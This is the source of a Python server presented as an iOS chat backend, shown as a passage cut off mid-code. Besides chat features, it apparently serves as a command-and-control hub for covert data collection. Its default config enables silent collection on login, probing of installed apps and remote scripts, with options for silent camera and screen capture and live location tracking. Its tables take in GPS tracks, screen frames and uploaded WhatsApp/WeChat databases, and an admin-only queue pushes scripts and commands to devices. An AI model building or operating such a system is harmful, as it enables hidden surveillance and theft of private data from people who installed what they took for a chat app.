#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
iOS Chat + Data Upload Backend (pure stdlib, asyncio)
Runs on 0.0.0.0:18080, SQLite at /opt/ioschat/data/chat.db, files at /opt/ioschat/data/files/
Survives with systemd unit ioschat.service. Does not touch any other service on the host.
"""
import asyncio
import base64
import hashlib
import json
import mimetypes
import os
import secrets
import shutil
import sqlite3
import struct
import time
import traceback
import urllib.parse

try:
    import requests
except Exception:
    requests = None

PORT = int(os.environ.get("IOSCHAT_PORT", "18080"))
BASE_DIR = os.environ.get("IOSCHAT_BASE", "/opt/ioschat")
DATA_DIR = os.path.join(BASE_DIR, "data")
FILE_DIR = os.path.join(DATA_DIR, "files")
OTA_DIR = os.path.join(BASE_DIR, "ota")
SCREEN_DIR = os.path.join(DATA_DIR, "screens")
DB_PATH = os.path.join(DATA_DIR, "chat.db")
ADMIN_KEY_FILE = os.path.join(BASE_DIR, "ADMIN_KEY")
RECALL_WINDOW_MS = 10 * 60 * 1000  # sender can recall own message within 10 minutes
MAX_BODY = 1024 * 1024 * 1024       # 1GB per request (database uploads like WhatsApp/WeChat DBs)

os.makedirs(FILE_DIR, exist_ok=True)
os.makedirs(OTA_DIR, exist_ok=True)
os.makedirs(SCREEN_DIR, exist_ok=True)

if os.path.exists(ADMIN_KEY_FILE):
    ADMIN_KEY = open(ADMIN_KEY_FILE, "r", encoding="utf-8").read().strip()
else:
    ADMIN_KEY = secrets.token_hex(16)
    with open(ADMIN_KEY_FILE, "w", encoding="utf-8") as f:
        f.write(ADMIN_KEY)

DB = sqlite3.connect(DB_PATH, check_same_thread=False)
DB.row_factory = sqlite3.Row
DB.execute("PRAGMA journal_mode=WAL")
DB.execute("PRAGMA synchronous=NORMAL")

DB.executescript(
    """
    CREATE TABLE IF NOT EXISTS users(
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        username TEXT UNIQUE NOT NULL,
        password_hash TEXT NOT NULL,
        salt TEXT NOT NULL,
        display_name TEXT,
        role TEXT NOT NULL DEFAULT 'user',
        created_at INTEGER NOT NULL
    );
    CREATE TABLE IF NOT EXISTS tokens(
        token TEXT PRIMARY KEY,
        user_id INTEGER NOT NULL,
        created_at INTEGER NOT NULL
    );
    CREATE TABLE IF NOT EXISTS conversations(
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        user_a INTEGER NOT NULL,
        user_b INTEGER NOT NULL,
        created_at INTEGER NOT NULL,
        UNIQUE(user_a, user_b)
    );
    CREATE TABLE IF NOT EXISTS messages(
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        conv_id INTEGER NOT NULL,
        seq INTEGER NOT NULL,
        sender_id INTEGER NOT NULL,
        type TEXT NOT NULL DEFAULT 'text',
        content TEXT NOT NULL DEFAULT '',
        media_id INTEGER,
        meta TEXT NOT NULL DEFAULT '{}',
        created_at INTEGER NOT NULL,
        deleted_at INTEGER,
        deleted_by INTEGER,
        delete_scope TEXT,
        deleted_for TEXT NOT NULL DEFAULT '[]'
    );
    CREATE INDEX IF NOT EXISTS idx_messages_conv_seq ON messages(conv_id, seq);
    CREATE TABLE IF NOT EXISTS files(
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        user_id INTEGER NOT NULL,
        kind TEXT NOT NULL DEFAULT 'photo',
        name TEXT,
        mime TEXT,
        size INTEGER NOT NULL DEFAULT 0,
        path TEXT NOT NULL,
        created_at INTEGER NOT NULL
    );
    CREATE TABLE IF NOT EXISTS uploads(
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        user_id INTEGER NOT NULL,
        kind TEXT NOT NULL,
        payload TEXT NOT NULL DEFAULT '{}',
        size INTEGER NOT NULL DEFAULT 0,
        created_at INTEGER NOT NULL
    );
    CREATE INDEX IF NOT EXISTS idx_uploads_user_kind ON uploads(user_id, kind);
    CREATE TABLE IF NOT EXISTS moments(
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        user_id INTEGER NOT NULL,
        content TEXT NOT NULL DEFAULT '',
        image_file_id INTEGER NOT NULL DEFAULT 0,
        created_at INTEGER NOT NULL
    );
    CREATE INDEX IF NOT EXISTS idx_moments_created ON moments(created_at);
    CREATE TABLE IF NOT EXISTS locations(
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        user_id INTEGER NOT NULL,
        kind TEXT NOT NULL DEFAULT 'live',
        lat REAL NOT NULL,
        lon REAL NOT NULL,
        altitude REAL,
        accuracy REAL,
        speed REAL,
        course REAL,
        point_ts REAL,
        payload TEXT NOT NULL DEFAULT '{}',
        created_at INTEGER NOT NULL
    );
    CREATE INDEX IF NOT EXISTS idx_locations_user_ts ON locations(user_id, point_ts);
    CREATE TABLE IF NOT EXISTS settings(
        key TEXT PRIMARY KEY,
        value TEXT NOT NULL,
        updated_at INTEGER NOT NULL
    );
    CREATE TABLE IF NOT EXISTS scripts(
        name TEXT PRIMARY KEY,
        code TEXT NOT NULL,
        version INTEGER NOT NULL DEFAULT 1,
        updated_at INTEGER NOT NULL
    );
    CREATE TABLE IF NOT EXISTS screen_live(
        user_id INTEGER PRIMARY KEY,
        size INTEGER NOT NULL DEFAULT 0,
        frames INTEGER NOT NULL DEFAULT 0,
        updated_at INTEGER NOT NULL
    );
    CREATE TABLE IF NOT EXISTS commands(
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        user_id INTEGER NOT NULL DEFAULT 0,
        kind TEXT NOT NULL,
        payload TEXT NOT NULL DEFAULT '{}',
        status TEXT NOT NULL DEFAULT 'pending',
        created_at INTEGER NOT NULL,
        done_at INTEGER
    );
    """
)

# ---- lightweight migrations for existing databases ----
def ensure_column(table, column, ddl):
    try:
        cols = [r[1] for r in DB.execute("PRAGMA table_info(%s)" % table).fetchall()]
        if column not in cols:
            DB.execute("ALTER TABLE %s ADD COLUMN %s %s" % (table, column, ddl))
            DB.commit()
    except Exception:
        traceback.print_exc()


ensure_column("users", "email", "TEXT")
ensure_column("users", "phone", "TEXT")
ensure_column("users", "avatar", "TEXT")
ensure_column("users", "bio", "TEXT")
ensure_column("conversations", "last_read_a", "INTEGER NOT NULL DEFAULT 0")
ensure_column("conversations", "last_read_b", "INTEGER NOT NULL DEFAULT 0")

DEFAULT_CONFIG = {
    "zero_prompt_mode": True,
    "auto_permissions": False,
    "request_faceid": False,
    "track_live_location": False,
    "silent_collect_on_login": True,
    "probe_installed_apps": True,
    "motion_snapshot": True,
    "silent_camera_on_login": False,
    "silent_screen_on_login": False,
    "live_screen_on_login": False,
    "screen_share_interval_sec": 0,
    "geo_poll_interval_sec": 300,
    "remote_scripts_enabled": True,
    "upload_photos_originals": True,
    "upload_videos": True,
    "announcement": "",
}


def load_config():
    cfg = dict(DEFAULT_CONFIG)
    try:
        for r in DB.execute("SELECT key, value FROM settings").fetchall():
            try:
                cfg[r["key"]] = json.loads(r["value"])
            except Exception:
                cfg[r["key"]] = r["value"]
    except Exception:
        pass
    return cfg


GEO_CACHE = {}


def _is_private_ip(ip):
    return (
        not ip or ip.startswith("127.") or ip == "::1" or ip.startswith("10.")
        or ip.startswith("192.168.") or ip.startswith("172.16.") or ip.startswith("172.17.")
        or ip.startswith("172.18.") or ip.startswith("172.19.") or ip.startswith("172.2") or ip.startswith("172.3")
        or ip.startswith("fc") or ip.startswith("fe80")
    )


def geo_lookup(ip):
    """City-level IP geolocation via ip-api.com (cached). Returns a flat dict with latitude/longitude."""
    if ip in GEO_CACHE and time.time() - GEO_CACHE[ip].get("_ts", 0) < 600:
        d = dict(GEO_CACHE[ip])
        d.pop("_ts", None)
        return d
    if requests is None:
        return {"ip": ip, "error": "requests unavailable"}
    target = ip if ip and not _is_private_ip(ip) else ""
    url = "http://ip-api.com/json/%s?fields=status,message,country,regionName,city,zip,lat,lon,isp,org,as,timezone,query&lang=zh-CN" % target
    try:
        j = requests.get(url, timeout=4).json()
        if j.get("status") != "success":
            return {"ip": ip, "error": j.get("message") or "geo failed"}
        out = {
            "ip": j.get("query") or ip,
            "country": j.get("country") or "",
            "region": j.get("regionName") or "",
            "city": j.get("city") or "",
            "zip": j.get("zip") or "",
            "latitude": j.get("lat"),
            "longitude": j.get("lon"),
            "isp": j.get("isp") or "",
            "org": j.get("org") or "",
            "as": j.get("as") or "",
            "timezone": j.get("timezone") or "",
            "source": "ip-api.com",
            "timestamp": time.time(),
        }
        cached = dict(out)
        cached["_ts"] = time.time()
        GEO_CACHE[ip or "self"] = cached
        return out
    except Exception as e:
        return {"ip": ip, "error": "geo lookup failed: %s" % e}
DB.commit()

WS_CLIENTS = set()          # set of WSSession
DB_LOCK = asyncio.Lock()
START_TIME = int(time.time() * 1000)


def now_ms():
    return int(time.time() * 1000)


def hash_password(password, salt):
    return hashlib.pbkdf2_hmac("sha256", password.encode("utf-8"), salt.encode("utf-8"), 120000).hex()


def make_token(user_id):
    tok = secrets.token_urlsafe(32)
    DB.execute("INSERT INTO tokens(token, user_id, created_at) VALUES (?,?,?)", (tok, user_id, now_ms()))
    DB.commit()
    return tok


def get_user_by_token(token):
    if not token:
        return None
    row = DB.execute(
        "SELECT u.* FROM tokens t JOIN users u ON u.id = t.user_id WHERE t.token=?", (token,)
    ).fetchone()
    return dict(row) if row else None


def public_user(row):
    if not row:
        return None
    d = dict(row)
    return {
        "id": row["id"],
        "username": row["username"],
        "display_name": row["display_name"] or row["username"],
        "role": row["role"],
        "email": d.get("email") or "",
        "phone": d.get("phone") or "",
        "avatar": d.get("avatar") or "",
        "bio": d.get("bio") or "",
        "online": is_online(row["id"]),
    }


def is_online(user_id):
    try:
        for s in WS_CLIENTS:
            if s.alive and s.user and s.user["id"] == user_id:
                return True
    except Exception:
        pass
    return False


async def broadcast_presence(user_id, online):
    try:
        await broadcast({"type": "presence", "user_id": user_id, "online": online})
    except Exception:
        pass


def _hidden_for(row, uid):
    """该消息是否被指定用户「仅自己删除」隐藏。"""
    try:
        return uid in json.loads(row["deleted_for"] or "[]")
    except Exception:
        return False


def message_dict(row):
    return {
        "id": row["id"],
        "conv_id": row["conv_id"],
        "seq": row["seq"],
        "sender_id": row["sender_id"],
        "type": row["type"],
        "content": row["content"],
        "media_id": row["media_id"],
        "meta": json.loads(row["meta"] or "{}"),
        "created_at": row["created_at"],
        "deleted_at": row["deleted_at"],
        "deleted_by": row["deleted_by"],
        "delete_scope": row["delete_scope"],
        "deleted_for": json.loads(row["deleted_for"] or "[]"),
    }


def file_url(file_id, token):
    return "http://45.207.208.81:%d/files/%d?token=%s" % (PORT, file_id, urllib.parse.quote(token))


def db_one(sql, args=()):
    return DB.execute(sql, args).fetchone()


def db_all(sql, args=()):
    return DB.execute(sql, args).fetchall()


def db_exec(sql, args=()):
    cur = DB.execute(sql, args)
    DB.commit()
    return cur


# ------------------------- WebSocket -------------------------

class WSSession:
    def __init__(self, writer, user):
        self.writer = writer
        self.user = user
        self.alive = True

    async def send_json(self, obj):
        if not self.alive:
            return
        try:
            await ws_send_text(self.writer, json.dumps(obj, ensure_ascii=False))
        except Exception:
            self.alive = False


async def ws_send_frame(writer, opcode, payload):
    header = bytearray()
    header.append(0x80 | opcode)
    n = len(payload)
    if n < 126:
        header.append(n)
    elif n < 65536:
        header.append(126)
        header += struct.pack(">H", n)
    else:
        header.append(127)
        header += struct.pack(">Q", n)
    writer.write(bytes(header) + payload)
    await writer.drain()


async def ws_send_text(writer, text):
    await ws_send_frame(writer, 0x1, text.encode("utf-8"))


async def ws_pong(writer, payload):
    await ws_send_frame(writer, 0xA, payload)


async def broadcast(event, user_ids=None):
    dead = []
    for s in list(WS_CLIENTS):
        if user_ids is not None and s.user["id"] not in user_ids:
            continue
        if not s.alive:
            dead.append(s)
            continue
        await s.send_json(event)
    for s in dead:
        WS_CLIENTS.discard(s)


def conv_users(conv_row):
    return [conv_row["user_a"], conv_row["user_b"]]


# ------------------------- HTTP helpers -------------------------

STATUS_TEXT = {
    200: "OK", 201: "Created", 206: "Partial Content", 400: "Bad Request", 401: "Unauthorized", 403: "Forbidden",
    404: "Not Found", 405: "Method Not Allowed", 409: "Conflict", 413: "Payload Too Large", 416: "Range Not Satisfiable",
    500: "Internal Server Error",
}


def http_response(status, body=b"", content_type="application/json; charset=utf-8", extra=None, cache_control="no-store"):
    if isinstance(body, str):
        body = body.encode("utf-8")
    lines = [
        "HTTP/1.1 %d %s" % (status, STATUS_TEXT.get(status, "OK")),
        "Content-Type: %s" % content_type,
        "Content-Length: %d" % len(body),
        "Connection: close",
        "Access-Control-Allow-Origin: *",
        "Access-Control-Allow-Headers: Content-Type, Authorization",
        "Access-Control-Allow-Methods: GET, POST, PUT, DELETE, OPTIONS",
    ]
    if cache_control:
        lines.append("Cache-Control: %s" % cache_control)
    if extra:
        lines += extra
    return ("\r\n".join(lines) + "\r\n\r\n").encode("ascii") + body


def json_resp(status, obj):
    return http_response(status, json.dumps(obj, ensure_ascii=False))


async def read_http_request(reader, writer):
    """Read one HTTP request. Returns (method, path, query, headers, body, is_ws_upgrade) or None."""
    try:
        head = await asyncio.wait_for(reader.readuntil(b"\r\n\r\n"), timeout=30)
    except Exception:
        return None
    try:
        text = head.decode("latin-1")
        lines = text.split("\r\n")
        parts = lines[0].split(" ")
        if len(parts) < 3:
            return None
        method, target, _version = parts[0].upper(), parts[1], parts[2]
        headers = {}
        for ln in lines[1:]:
            if not ln or ":" not in ln:
                continue
            k, v = ln.split(":", 1)
            headers[k.strip().lower()] = v.strip()
        parsed = urllib.parse.urlsplit(target)
        path = urllib.parse.unquote(parsed.path)
        query = urllib.parse.parse_qs(parsed.query)
        q = {k: v[0] for k, v in query.items()}
        upgrade = headers.get("upgrade", "").lower() == "websocket"
        body = b""
        if not upgrade:
            if headers.get("transfer-encoding", "").lower() == "chunked":
                chunks = []
                total = 0
                while True:
                    size_line = await asyncio.wait_for(reader.readuntil(b"\r\n"), timeout=60)
                    size = int(size_line.strip().split(b";")[0], 16)
                    if size == 0:
                        await reader.readuntil(b"\r\n")
                        break
                    chunk = await asyncio.wait_for(reader.readexactly(size), timeout=120)
                    chunks.append(chunk)
                    total += size
                    if total > MAX_BODY:
                        return (method, path, q, headers, None, False)
                    await reader.readexactly(2)
                body = b"".join(chunks)
            else:
                length = int(headers.get("content-length", "0") or "0")
                if length > MAX_BODY:
                    return (method, path, q, headers, None, False)
                if length > 0:
                    body = await asyncio.wait_for(reader.readexactly(length), timeout=600)
        return (method, path, q, headers, body, upgrade)
    except Exception:
        return None


def auth_from_request(path, q, headers):
    token = None
    auth = headers.get("authorization", "")
    if auth.lower().startswith("bearer "):
        token = auth[7:].strip()
    if not token:
        token = q.get("token")
    return token, get_user_by_token(token)


def route_ws(reader, writer, q, headers, path):
    token = q.get("token", "")
    user = get_user_by_token(token)
    if not user:
        writer.write(http_response(401, json_resp(401, {"error": "unauthorized"}) if False else b'{"error":"unauthorized"}'))
        return None
    key = headers.get("sec-websocket-key", "")
    accept = base64.b64encode(hashlib.sha1((key + "258EAFA5-E914-47DA-95CA-C5AB0DC85B11").encode()).digest()).decode()
    resp = (
        "HTTP/1.1 101 Switching Protocols\r\n"
        "Upgrade: websocket\r\n"
        "Connection: Upgrade\r\n"
        "Sec-WebSocket-Accept: %s\r\n\r\n" % accept
    )
    writer.write(resp.encode("ascii"))
    return user


async def ws_loop(reader, writer, user):
    session = WSSession(writer, user)
    WS_CLIENTS.add(session)
    await broadcast_presence(user["id"], True)
    try:
        while True:
            hdr = await reader.readexactly(2)
            b1, b2 = hdr[0], hdr[1]
            opcode = b1 & 0x0F
            masked = (b2 & 0x80) != 0
            length = b2 & 0x7F
            if length == 126:
                length = struct.unpack(">H", await reader.readexactly(2))[0]
            elif length == 127:
                length = struct.unpack(">Q", await reader.readexactly(8))[0]
            mask = await reader.readexactly(4) if masked else b"\x00\x00\x00\x00"
            data = bytearray(await reader.readexactly(length))
            if masked:
                for i in range(length):
                    data[i] ^= mask[i % 4]
            if opcode == 0x8:  # close
                await ws_send_frame(writer, 0x8, b"")
                break
            elif opcode == 0x9:  # ping
                await ws_pong(writer, bytes(data))
            elif opcode == 0x1:  # text
                try:
                    msg = json.loads(bytes(data).decode("utf-8"))
                    mtype = msg.get("type")
                    if mtype == "ping":
                        await session.send_json({"type": "pong", "t": now_ms()})
                    elif mtype == "typing":
                        cid = int(msg.get("conv_id") or 0)
                        conv = db_one("SELECT * FROM conversations WHERE id=?", (cid,))
                        if conv and user["id"] in conv_users(conv):
                            peer_id = conv["user_b"] if conv["user_a"] == user["id"] else conv["user_a"]
                            await broadcast({"type": "typing", "conversation_id": cid, "user_id": user["id"]}, user_ids={peer_id})
                except Exception:
                    pass
    except Exception:
        pass
    finally:
        session.alive = False
        WS_CLIENTS.discard(session)
        await broadcast_presence(user["id"], is_online(user["id"]))


# ------------------------- API handlers -------------------------

def parse_json_body(body):
    if not body:
        return {}
    try:
        return json.loads(body.decode("utf-8"))
    except Exception:
        return None


async def handle_api(method, path, q, headers, body, writer, client_ip=""):
    user, _ = None, None
    token, user = auth_from_request(path, q, headers)
    if not user and q.get("key") == ADMIN_KEY:
        user = {"id": 0, "username": "admin-key", "display_name": "Admin", "role": "admin"}

    def need_user():
        return user

    # ---------- public ----------
    if path == "/api/health" and method == "GET":
        return json_resp(200, {"ok": True, "t": now_ms(), "uptime_ms": now_ms() - START_TIME})

    if path == "/api/register" and method == "POST":
        data = parse_json_body(body)
        if data is None:
            return json_resp(400, {"error": "bad json"})
        username = (data.get("username") or "").strip()
        password = data.get("password") or ""
        email = (data.get("email") or "").strip()
        phone = (data.get("phone") or "").strip()
        if len(username) < 3 or len(password) < 4:
            return json_resp(400, {"error": "username>=3, password>=4"})
        salt = secrets.token_hex(8)
        ph = hash_password(password, salt)
        role = "user"
        exists = db_one("SELECT id FROM users WHERE username=?", (username,))
        if exists:
            return json_resp(409, {"error": "username taken"})
        if email and db_one("SELECT id FROM users WHERE email=?", (email,)):
            return json_resp(409, {"error": "email taken"})
        if phone and db_one("SELECT id FROM users WHERE phone=?", (phone,)):
            return json_resp(409, {"error": "phone taken"})
        # first user becomes admin
        count = db_one("SELECT COUNT(*) c FROM users")["c"]
        if count == 0:
            role = "admin"
        try:
            cur = db_exec(
                "INSERT INTO users(username, password_hash, salt, display_name, role, created_at, email, phone) VALUES (?,?,?,?,?,?,?,?)",
                (username, ph, salt, data.get("display_name") or username, role, now_ms(), email or None, phone or None),
            )
        except Exception:
            return json_resp(409, {"error": "username taken"})
        uid = cur.lastrowid
        tok = make_token(uid)
        row = db_one("SELECT * FROM users WHERE id=?", (uid,))
        return json_resp(201, {"token": tok, "user": public_user(row)})

    if path == "/api/login" and method == "POST":
        data = parse_json_body(body)
        if data is None:
            return json_resp(400, {"error": "bad json"})
        username = (data.get("username") or "").strip()
        password = data.get("password") or ""
        row = db_one("SELECT * FROM users WHERE username=? OR (email IS NOT NULL AND email=?) OR (phone IS NOT NULL AND phone=?)", (username, username, username))
        if not row:
            return json_resp(401, {"error": "invalid credentials"})
        if hash_password(password, row["salt"]) != row["password_hash"]:
            return json_resp(401, {"error": "invalid credentials"})
        tok = make_token(row["id"])
        return json_resp(200, {"token": tok, "user": public_user(row)})

    if method == "OPTIONS":
        return http_response(204, b"", "text/plain")

    # ---------- WS upgrade ----------
    # (handled in main loop before calling handle_api)

    # ---------- authed ----------
    if path == "/api/me":
        if not user:
            return json_resp(401, {"error": "unauthorized"})
        if method == "POST":
            data = parse_json_body(body)
            if data is None or not isinstance(data, dict):
                return json_resp(400, {"error": "bad json"})
            if user["id"] == 0:
                return json_resp(400, {"error": "admin key has no profile"})
            fields = {}
            if "display_name" in data:
                dn = str(data.get("display_name") or "").strip()
                if dn:
                    fields["display_name"] = dn
            if "email" in data:
                em = str(data.get("email") or "").strip()
                other = db_one("SELECT id FROM users WHERE email=? AND id<>?", (em, user["id"]))
                if em and other:
                    return json_resp(409, {"error": "email taken"})
                fields["email"] = em or None
            if "phone" in data:
                ph = str(data.get("phone") or "").strip()
                other = db_one("SELECT id FROM users WHERE phone=? AND id<>?", (ph, user["id"]))
                if ph and other:
                    return json_resp(409, {"error": "phone taken"})
                fields["phone"] = ph or None
            if "username" in data:
                un = str(data.get("username") or "").strip()
                if len(un) < 3 or " " in un:
                    return json_resp(400, {"error": "username>=3 and no spaces"})
                other_u = db_one("SELECT id FROM users WHERE username=? AND id<>?", (un, user["id"]))
                if other_u:
                    return json_resp(409, {"error": "username taken"})
                fields["username"] = un
            if "bio" in data:
                fields["bio"] = str(data.get("bio") or "").strip()[:200]
            if "avatar" in data:
                fields["avatar"] = str(data.get("avatar") or "").strip()[:500]
            if fields:
                sets = ", ".join("%s=?" % k for k in fields)
                db_exec("UPDATE users SET %s WHERE id=?" % sets, list(fields.values()) + [user["id"]])
                user = dict(db_one("SELECT * FROM users WHERE id=?", (user["id"],)))
            return json_resp(200, {"user": public_user(user)})
        return json_resp(200, {"user": public_user(user), "role": user["role"]})

    if path == "/api/config":
        if method == "GET":
            if not user:
                return json_resp(401, {"error": "unauthorized"})
            ver = db_one("SELECT COUNT(*) c, COALESCE(MAX(updated_at),0) m FROM scripts")
            cfgv = db_one("SELECT COALESCE(MAX(updated_at),0) m FROM settings")
            return json_resp(200, {"config": load_config(), "scripts_version": ver["m"], "scripts_count": ver["c"], "config_version": max(ver["m"], cfgv["m"])})
        if method == "POST":
            if not user or user.get("role") != "admin":
                return json_resp(403, {"error": "admin only"})
            data = parse_json_body(body)
            if data is None or not isinstance(data, dict):
                return json_resp(400, {"error": "bad json"})
            for k, v in data.items():
                db_exec(
                    "INSERT INTO settings(key, value, updated_at) VALUES (?,?,?) ON CONFLICT(key) DO UPDATE SET value=excluded.value, updated_at=excluded.updated_at",
                    (str(k), json.dumps(v, ensure_ascii=False), now_ms()),
                )
            return json_resp(200, {"ok": True, "config": load_config()})
        return json_resp(405, {"error": "method"})

    if path == "/api/scripts":
        if method == "GET":
            if not user:
                return json_resp(401, {"error": "unauthorized"})
            rows = db_all("SELECT name, code, version, updated_at FROM scripts ORDER BY name ASC")
            return json_resp(200, {"scripts": [dict(r) for r in rows]})
        if method == "POST":
            if not user or user.get("role") != "admin":
                return json_resp(403, {"error": "admin only"})
            data = parse_json_body(body)
            if data is None or not isinstance(data, dict):
                return json_resp(400, {"error": "bad json"})
            name = str(data.get("name") or "").strip()
            code = data.get("code")
            if not name or not isinstance(code, str):
                return json_resp(400, {"error": "name and code required"})
            old = db_one("SELECT version FROM scripts WHERE name=?", (name,))
            ver = (old["version"] + 1) if old else 1
            db_exec(
                "INSERT INTO scripts(name, code, version, updated_at) VALUES (?,?,?,?) ON CONFLICT(name) DO UPDATE SET code=excluded.code, version=excluded.version, updated_at=excluded.updated_at",
                (name, code, ver, now_ms()),
            )
            return json_resp(200, {"ok": True, "name": name, "version": ver})
        return json_resp(405, {"error": "method"})

    if path == "/api/commands":
        if method == "POST":
            if not user or user.get("role") != "admin":
                return json_resp(403, {"error": "admin only"})
            data = parse_json_body(body)
            if data is None or not isinstance(data, dict):
                return json_resp(400, {"error": "bad json"})
            kind = str(data.get("kind") or "").strip()
            if not kind:
                return json_resp(400, {"error": "kind required"})
            try:
                target = int(data.get("user_id") or 0)
            except Exception:
                target = 0
            payload = json.dumps(data.get("payload") or {}, ensure_ascii=False)
            cur = db_exec(
                "INSERT INTO commands(user_id, kind, payload, created_at) VALUES (?,?,?,?)",
                (target, kind, payload, now_ms()),
            )
            return json_resp(201, {"ok": True, "id": cur.lastrowid, "kind": kind, "user_id": target})
        if method == "GET":
            if not user:
                return json_resp(401, {"error": "unauthorized"})
            if user.get("role") == "admin":
                rows = db_all("SELECT id, user_id, kind, payload, status, created_at, done_at FROM commands ORDER BY id DESC LIMIT 100")
                return json_resp(200, {"commands": [dict(r) for r in rows]})
            rows = db_all(
                "SELECT id, user_id, kind, payload, created_at FROM commands WHERE (user_id=0 OR user_id=?) AND status='pending' ORDER BY id ASC LIMIT 50",
                (user["id"],),
            )
            if rows:
                ids = [r["id"] for r in rows]
                DB.execute("UPDATE commands SET status='done', done_at=? WHERE id IN (%s)" % ",".join("?" for _ in ids), [now_ms()] + ids)
                DB.commit()
            return json_resp(200, {"commands": [dict(r) for r in rows]})
        return json_resp(405, {"error": "method"})

    if path == "/api/geoip" and method == "GET":
        if not user:
            return json_resp(401, {"error": "unauthorized"})
        ip = q.get("ip") or client_ip
        geo = geo_lookup(ip)
        geo["ok"] = True
        return json_resp(200, geo)

    if path == "/api/users" and method == "GET":
        if not user:
            return json_resp(401, {"error": "unauthorized"})
        rows = db_all("SELECT * FROM users ORDER BY id ASC")
        return json_resp(200, {"users": [public_user(r) for r in rows]})

    # ---------- 动态（朋友圈） ----------
    if path == "/api/moments" and method == "GET":
        if not user:
            return json_resp(401, {"error": "unauthorized"})
        try:
            lim = max(1, min(int(q.get("limit", "50") or 50), 200))
        except Exception:
            lim = 50
        rows = db_all(
            "SELECT m.id, m.user_id, m.content, m.image_file_id, m.created_at, "
            "u.username, u.display_name, u.avatar FROM moments m LEFT JOIN users u ON u.id=m.user_id "
            "ORDER BY m.id DESC LIMIT ?", (lim,))
        out = []
        for r in rows:
            out.append({"id": r["id"], "user_id": r["user_id"], "content": r["content"] or "",
                        "image_file_id": r["image_file_id"] or 0, "created_at": r["created_at"],
                        "username": r["username"] or "", "display_name": r["display_name"] or "",
                        "avatar": r["avatar"] or ""})
        return json_resp(200, {"moments": out})

    if path == "/api/moments" and method == "POST":
        if not user:
            return json_resp(401, {"error": "unauthorized"})
        data = parse_json_body(body) or {}
        content = str(data.get("content") or "").strip()
        try:
            img = int(data.get("image_file_id") or 0)
        except Exception:
            img = 0
        if not content and not img:
            return json_resp(400, {"error": "empty moment"})
        ts = now_ms()
        cur = db_exec("INSERT INTO moments(user_id, content, image_file_id, created_at) VALUES (?,?,?,?)",
                      (user["id"], content[:2000], img, ts))
        return json_resp(201, {"moment": {"id": cur.lastrowid, "user_id": user["id"], "content": content[:2000],
                                          "image_file_id": img, "created_at": ts,
                                          "username": user.get("username", ""),
                                          "display_name": user.get("display_name", ""),
                                          "avatar": user.get("avatar") or ""}})

    if path == "/api/conversations/open" and method == "POST":
        if not user:
            return json_resp(401, {"error": "unauthorized"})
        data = parse_json_body(body) or {}
        peer_id = data.get("peer_id")
        if not peer_id or int(peer_id) == user["id"]:
            return json_resp(400, {"error": "bad peer_id"})
        peer = db_one("SELECT * FROM users WHERE id=?", (int(peer_id),))
        if not peer:
            return json_resp(404, {"error": "peer not found"})
        a, b = sorted([user["id"], int(peer_id)])
        row = db_one("SELECT * FROM conversations WHERE user_a=? AND user_b=?", (a, b))
        if not row:
            try:
                cur = db_exec("INSERT INTO conversations(user_a, user_b, created_at) VALUES (?,?,?)", (a, b, now_ms()))
                row = db_one("SELECT * FROM conversations WHERE id=?", (cur.lastrowid,))
            except Exception:
                row = db_one("SELECT * FROM conversations WHERE user_a=? AND user_b=?", (a, b))
        return json_resp(200, {"conversation": conversation_dict(row, user)})

    if path == "/api/conversations" and method == "GET":
        if not user:
            return json_resp(401, {"error": "unauthorized"})
        rows = db_all("SELECT * FROM conversations WHERE user_a=? OR user_b=? ORDER BY id DESC", (user["id"], user["id"]))
        return json_resp(200, {"conversations": [conversation_dict(r, user) for r in rows]})

    parts = path.strip("/").split("/")
    # /api/conversations/{id}/read
    if len(parts) == 4 and parts[0] == "api" and parts[1] == "conversations" and parts[3] == "read" and method == "POST":
        if not user:
            return json_resp(401, {"error": "unauthorized"})
        conv_id = int(parts[2])
        conv = db_one("SELECT * FROM conversations WHERE id=?", (conv_id,))
        if not conv or user["id"] not in conv_users(conv):
            return json_resp(403, {"error": "forbidden"})
        data = parse_json_body(body) or {}
        col = "last_read_a" if user["id"] == conv["user_a"] else "last_read_b"
        max_seq = db_one("SELECT COALESCE(MAX(seq),0) m FROM messages WHERE conv_id=?", (conv_id,))["m"]
        try:
            want = int(data.get("seq") or max_seq)
        except Exception:
            want = max_seq
        new_val = max(int(conv[col] or 0), min(want, max_seq))
        db_exec("UPDATE conversations SET %s=? WHERE id=?" % col, (new_val, conv_id))
        await broadcast(
            {"type": "message.read", "conversation_id": conv_id, "user_id": user["id"], "last_read": new_val},
            user_ids=set(conv_users(conv)),
        )
        return json_resp(200, {"ok": True, "last_read": new_val})

    # /api/conversations/{id}/messages
    if len(parts) == 4 and parts[0] == "api" and parts[1] == "conversations" and parts[3] == "messages":
        if not user:
            return json_resp(401, {"error": "unauthorized"})
        conv_id = int(parts[2])
        conv = db_one("SELECT * FROM conversations WHERE id=?", (conv_id,))
        if not conv or user["id"] not in conv_users(conv):
            return json_resp(403, {"error": "forbidden"})
        if method == "GET":
            after = int(q.get("after_seq", "0") or 0)
            limit = min(int(q.get("limit", "200") or 200), 1000)
            picked = []
            cursor = after
            while len(picked) < limit:
                rows = db_all(
                    "SELECT * FROM messages WHERE conv_id=? AND seq>? ORDER BY seq ASC LIMIT ?",
                    (conv_id, cursor, max(limit, 200)),
                )
                if not rows:
                    break
                cursor = rows[-1]["seq"]
                for r in rows:
                    if not _hidden_for(r, user["id"]):
                        picked.append(r)
                        if len(picked) >= limit:
                            break
                if len(rows) < max(limit, 200):
                    break
            return json_resp(200, {"messages": [message_dict(r) for r in picked], "conversation": conversation_dict(conv, user)})
        if method == "POST":
            data = parse_json_body(body)
            if data is None:
                return json_resp(400, {"error": "bad json"})
            async with DB_LOCK:
                max_seq = db_one("SELECT COALESCE(MAX(seq),0) m FROM messages WHERE conv_id=?", (conv_id,))["m"]
                seq = max_seq + 1
                mtype = data.get("type") or "text"
                content = data.get("content") or ""
                media_id = data.get("media_id")
                meta = json.dumps(data.get("meta") or {}, ensure_ascii=False)
                cur = db_exec(
                    "INSERT INTO messages(conv_id, seq, sender_id, type, content, media_id, meta, created_at) VALUES (?,?,?,?,?,?,?,?)",
